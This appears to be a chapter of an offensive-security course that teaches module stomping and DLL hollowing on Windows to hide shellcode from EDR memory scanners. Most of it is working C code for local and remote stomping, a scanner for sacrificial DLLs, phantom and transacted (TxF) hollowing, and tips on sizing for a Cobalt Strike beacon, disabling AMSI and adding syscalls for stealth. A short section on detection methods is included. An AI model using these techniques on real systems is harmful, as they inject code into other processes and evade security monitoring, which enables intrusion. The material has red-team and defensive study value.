# 13 - Module Stomping & DLL Hollowing

## The Problem Module Stomping Solves

Every injection technique in Chapter 12 allocates **new memory** to hold the shellcode. That memory is flagged as **Private** (not backed by a file on disk) and **Executable**. EDR memory scanners look for exactly this:

```
Memory scan finds:
  0x1A0040000 - 0x1A0050000
    Type: Private          ← not backed by any DLL/EXE on disk
    Protection: Execute    ← executable
    Content: looks like code

Verdict: SHELLCODE - unbacked executable memory
```

Module stomping eliminates this signal by placing shellcode into memory that **belongs to a legitimate DLL**, so it appears backed by a real file on disk.

## How Module Stomping Works

Instead of allocating new memory:
1. Load a legitimate DLL into the process
2. Overwrite its code section (`.text`) with your shellcode
3. Execute from the DLL's memory region

```
Before stomping:
  0x7FFB0A000000  mshtml.dll .text section  [original DLL code]
    Type: Image (backed by C:\Windows\System32\mshtml.dll)
    Protection: Execute + Read

After stomping:
  0x7FFB0A000000  mshtml.dll .text section  [YOUR SHELLCODE]
    Type: Image (still says mshtml.dll!)
    Protection: Execute + Read
```

EDR sees code running from `mshtml.dll`'s memory - a legitimate Microsoft DLL.

## Implementation

### Step-by-Step

```c
#include <windows.h>

void module_stomp(unsigned char *shellcode, size_t sc_size) {
    // 1. Load a sacrificial DLL
    HMODULE hMod = LoadLibraryA("mshtml.dll");
    if (!hMod) return;

    // 2. Parse PE headers to find .text section
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)hMod;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((BYTE*)hMod + dos->e_lfanew);

    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(nt);
    PVOID text_addr = NULL;
    DWORD text_size = 0;

    for (int i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (memcmp(section[i].Name, ".text", 5) == 0) {
            text_addr = (PVOID)((BYTE*)hMod + section[i].VirtualAddress);
            text_size = section[i].Misc.VirtualSize;
            break;
        }
    }

    if (!text_addr || sc_size > text_size) return;  // shellcode too large

    // 3. Make the .text section writable
    DWORD old_protect;
    VirtualProtect(text_addr, text_size, PAGE_READWRITE, &old_protect);

    // 4. Overwrite with shellcode
    memcpy(text_addr, shellcode, sc_size);

    // Optional: fill remaining space with NOPs or random data
    if (sc_size < text_size) {
        memset((BYTE*)text_addr + sc_size, 0x90, text_size - sc_size);
    }

    // 5. Restore executable permissions
    VirtualProtect(text_addr, text_size, PAGE_EXECUTE_READ, &old_protect);

    // 6. Execute
    // Option A: Direct call
    ((void(*)())text_addr)();

    // Option B: Create thread (call stack originates from mshtml.dll memory)
    HANDLE hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)text_addr,
                                   NULL, 0, NULL);
    WaitForSingleObject(hThread, INFINITE);

    // Option C: Callback (cleanest call stack)
    EnumDesktopsA(GetProcessWindowStation(), (DESKTOPENUMPROCA)text_addr, 0);
}
```

### Remote Module Stomping (Into Another Process)

```c
void remote_module_stomp(HANDLE hProcess, unsigned char *shellcode, size_t sc_size) {
    // 1. Force the target to load the sacrificial DLL
    HMODULE hKernel32 = GetModuleHandle("kernel32.dll");
    FARPROC pLoadLib = GetProcAddress(hKernel32, "LoadLibraryA");

    char dll_name[] = "mshtml.dll";
    LPVOID remote_name = VirtualAllocEx(hProcess, NULL, sizeof(dll_name),
                                         MEM_COMMIT, PAGE_READWRITE);
    WriteProcessMemory(hProcess, remote_name, dll_name, sizeof(dll_name), NULL);

    HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0,
                                         (LPTHREAD_START_ROUTINE)pLoadLib,
                                         remote_name, 0, NULL);
    WaitForSingleObject(hThread, INFINITE);

    // Get the base address of the loaded DLL
    // (enumerate modules in target, or LoadLibraryA returns the base in RAX)
    DWORD exitCode;
    GetExitCodeThread(hThread, &exitCode);
    HMODULE remote_mod = (HMODULE)(ULONG_PTR)exitCode;  // simplified

    // 2. Calculate .text address (same offsets as local copy)
    HMODULE local_mod = LoadLibraryA("mshtml.dll");
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)local_mod;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((BYTE*)local_mod + dos->e_lfanew);
    PIMAGE_SECTION_HEADER sec = IMAGE_FIRST_SECTION(nt);

    DWORD text_rva = 0, text_sz = 0;
    for (int i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (memcmp(sec[i].Name, ".text", 5) == 0) {
            text_rva = sec[i].VirtualAddress;
            text_sz = sec[i].Misc.VirtualSize;
            break;
        }
    }

    PVOID remote_text = (BYTE*)remote_mod + text_rva;

    // 3. Change target's .text to writable
    DWORD old;
    VirtualProtectEx(hProcess, remote_text, text_sz, PAGE_READWRITE, &old);

    // 4. Write shellcode
    WriteProcessMemory(hProcess, remote_text, shellcode, sc_size, NULL);

    // 5. Restore to executable
    VirtualProtectEx(hProcess, remote_text, text_sz, PAGE_EXECUTE_READ, &old);

    // 6. Execute via APC or remote thread
    // Thread start address is inside mshtml.dll's memory - looks legitimate
    CreateRemoteThread(hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)remote_text,
                       NULL, 0, NULL);
}
```

## Choosing a Sacrificial DLL

The DLL you stomp must meet specific criteria:

### Must-Have

1. **Large enough .text section** - must fit your shellcode (Cobalt Strike beacon is ~300KB)
2. **Not critical to the process** - stomping it shouldn't crash the host
3. **Not integrity-checked** - some DLLs are verified at runtime

### Nice-to-Have

4. **Commonly loaded** - a DLL that many processes load won't stand out
5. **Large export table** - more exports = more legitimate-looking
6. **Not frequently called** - its functions won't be called after stomping (would crash)

### Common Choices

| DLL | .text Size | Notes |
|-----|-----------|-------|
| mshtml.dll | ~2.5 MB | IE rendering engine, rarely used in modern apps |
| chakra.dll | ~1.8 MB | Edge Legacy JS engine, rarely used |
| clrjit.dll | ~500 KB | .NET JIT compiler, good if process doesn't use .NET |
| dbghelp.dll | ~400 KB | Debug helpers, rarely called |
| wbemdisp.dll | ~200 KB | WMI scripting, commonly available |
| amsi.dll | ~80 KB | Small but stomping it also disables AMSI |
| xpsservices.dll | ~1 MB | XPS document handling, rarely used |

### Finding Suitable DLLs Programmatically

```c
// Enumerate DLLs in System32, check .text section size
WIN32_FIND_DATA fd;
HANDLE hFind = FindFirstFile("C:\\Windows\\System32\\*.dll", &fd);

do {
    char path[MAX_PATH];
    snprintf(path, sizeof(path), "C:\\Windows\\System32\\%s", fd.cFileName);

    // Load without executing DllMain
    HMODULE hMod = LoadLibraryExA(path, NULL, DONT_RESOLVE_DLL_REFERENCES);
    if (!hMod) continue;

    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)hMod;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((BYTE*)hMod + dos->e_lfanew);
    PIMAGE_SECTION_HEADER sec = IMAGE_FIRST_SECTION(nt);

    for (int i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (memcmp(sec[i].Name, ".text", 5) == 0 && sec[i].Misc.VirtualSize > 300000) {
            printf("[+] %s - .text size: %d bytes\n", fd.cFileName, sec[i].Misc.VirtualSize);
        }
    }
    FreeLibrary(hMod);
} while (FindNextFile(hFind, &fd));
```

## Phantom DLL Hollowing

A variation that loads a DLL from a **different path** than usual, making it harder for EDR to correlate:

```c
// Instead of loading from System32, copy the DLL to a temp location
// and load from there - the VAD entry shows a different path

CopyFile("C:\\Windows\\System32\\mshtml.dll", "C:\\Users\\Public\\mshtml.dll", FALSE);
HMODULE hMod = LoadLibraryA("C:\\Users\\Public\\mshtml.dll");

// Stomp it
// ...

// Clean up the copy
DeleteFile("C:\\Users\\Public\\mshtml.dll");
// DLL remains loaded even after file is deleted
```

**Advanced variant - load from a non-existent path:**

Use `NtCreateSection` with a transacted or deleted file to create a section that points to a file that doesn't exist on disk. The DLL appears loaded but the backing file can't be found for verification.

## Transacted DLL Hollowing (TxF)

Uses NTFS transactions to load a DLL from a file that exists only within the transaction:

```c
// 1. Create a transaction
HANDLE hTransaction;
NtCreateTransaction(&hTransaction, TRANSACTION_ALL_ACCESS, NULL, NULL, NULL, 0, 0, NULL, NULL, NULL);

// 2. Open a legitimate DLL within the transaction
HANDLE hFile = CreateFileTransacted("C:\\Windows\\System32\\mshtml.dll",
    GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING,
    FILE_ATTRIBUTE_NORMAL, NULL, hTransaction, NULL, NULL);

// 3. Create a section from the transacted file
HANDLE hSection;
NtCreateSection(&hSection, SECTION_ALL_ACCESS, NULL, NULL,
                PAGE_READONLY, SEC_IMAGE, hFile);

// 4. Map the section into our process
PVOID base = NULL;
SIZE_T viewSize = 0;
NtMapViewOfSection(hSection, GetCurrentProcess(), &base, 0, 0,
                   NULL, &viewSize, ViewUnmap, 0, PAGE_EXECUTE_READWRITE);

// 5. Rollback the transaction
NtRollbackTransaction(hTransaction, TRUE);
CloseHandle(hFile);

// 6. Find .text and stomp it with shellcode
// The mapped image looks like mshtml.dll but came from a rolled-back transaction
// EDR can't re-read the file to verify integrity
```

## Detection Methods

### Memory Integrity Checking

EDR compares the in-memory copy of a DLL's `.text` section against the file on disk:

```
On disk:  mshtml.dll .text = [original bytes: 4C 8B DC 49 89 5B ...]
In memory: mshtml.dll .text = [shellcode: FC 48 83 E4 F0 E8 ...]

MISMATCH → module stomping detected
```

This is the primary detection method. It's expensive (must read and compare every DLL) so it's usually done on trigger rather than continuously.

### Private Pages in Image-Backed Regions

When you `VirtualProtect` a page to writable and modify it, Windows creates a **private copy** (Copy-on-Write). The page transitions from being file-backed to privately modified:

```
Before stomping:
  mshtml.dll .text page → backed by mshtml.dll on disk (shared)

After stomping:
  mshtml.dll .text page → private modified copy (not shared)
```

EDR can check the Working Set information to identify which pages have been privately modified in image-backed regions. Modified pages in DLL code sections are anomalous.

### Suspicious VirtualProtect Patterns

`VirtualProtect` on a DLL's `.text` section (changing to `PAGE_READWRITE` then back to `PAGE_EXECUTE_READ`) is itself suspicious. Normal applications don't modify their loaded DLL code.

### Module Load from Unusual Paths

If you loaded the DLL from a non-standard path (phantom hollowing), EDR can flag DLLs loaded from unexpected directories.

### ETW Image Load Events

The `PsSetLoadImageNotifyRoutine` callback fires when the sacrificial DLL is loaded. If a process loads `mshtml.dll` but never uses any HTML rendering, that's suspicious contextually.

## Module Stomping + Syscalls

For maximum stealth, combine module stomping with direct/indirect syscalls:

```c
// Use indirect syscalls for:
// - NtProtectVirtualMemory (instead of VirtualProtect)
// - NtCreateThreadEx (instead of CreateThread)
// - NtAllocateVirtualMemory (if needed for setup)

// The result:
// 1. No user-mode hooks see the memory protection changes
// 2. The shellcode runs from a legitimate DLL's memory
// 3. Call stack shows execution from mshtml.dll (backed by file)
// 4. No new memory allocation (uses existing DLL memory)
```

---

## Key Takeaways

1. Module stomping solves the "unbacked executable memory" detection by placing shellcode in legitimate DLL memory
2. The `.text` section of a sacrificial DLL is overwritten with shellcode - EDR sees code running from a real DLL
3. The sacrificial DLL must be large enough, non-critical, and preferably something commonly loaded
4. Phantom DLL hollowing and TxF transacted hollowing add layers by manipulating the backing file
5. Primary detection is memory integrity checking (comparing disk vs memory) and private page tracking
6. `VirtualProtect` on DLL code sections is itself an IOC - combine with syscalls to avoid the hooked API
7. Module stomping is most effective when combined with indirect syscalls and call stack spoofing

---

[← Previous: 12 - Process Injection](12-process-injection.md) | [Next: 14 - Direct & Indirect Syscalls →](14-syscalls.md)
